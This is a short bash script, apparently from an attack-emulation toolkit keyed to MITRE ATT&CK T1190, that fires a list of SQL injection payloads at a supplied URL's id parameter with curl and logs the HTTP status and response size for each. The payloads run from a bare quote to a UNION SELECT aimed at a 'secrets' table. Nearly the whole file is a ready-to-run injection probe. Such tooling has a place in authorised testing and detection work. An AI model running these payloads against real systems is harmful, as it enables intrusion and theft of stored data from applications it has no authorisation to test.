#!/bin/bash
# T1190 Exploit Public-Facing Application.  --url http://host/path (tham số id)
source "$(dirname "$0")/_lib.sh"; parse_args "$@"; require ARG_url
payloads=(
  "1'"
  "1 OR 1=1"
  "1' UNION SELECT 1,2,3--"
  "1' UNION SELECT name,value,3 FROM secrets--"
)
for p in "${payloads[@]}"; do
  enc=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))' "$p")
  code=$(curl -s -o /tmp/resp -w '%{http_code}' "${ARG_url}?id=${enc}")
  log "payload=[$p] -> HTTP $code ($(wc -c < /tmp/resp) bytes)"
done
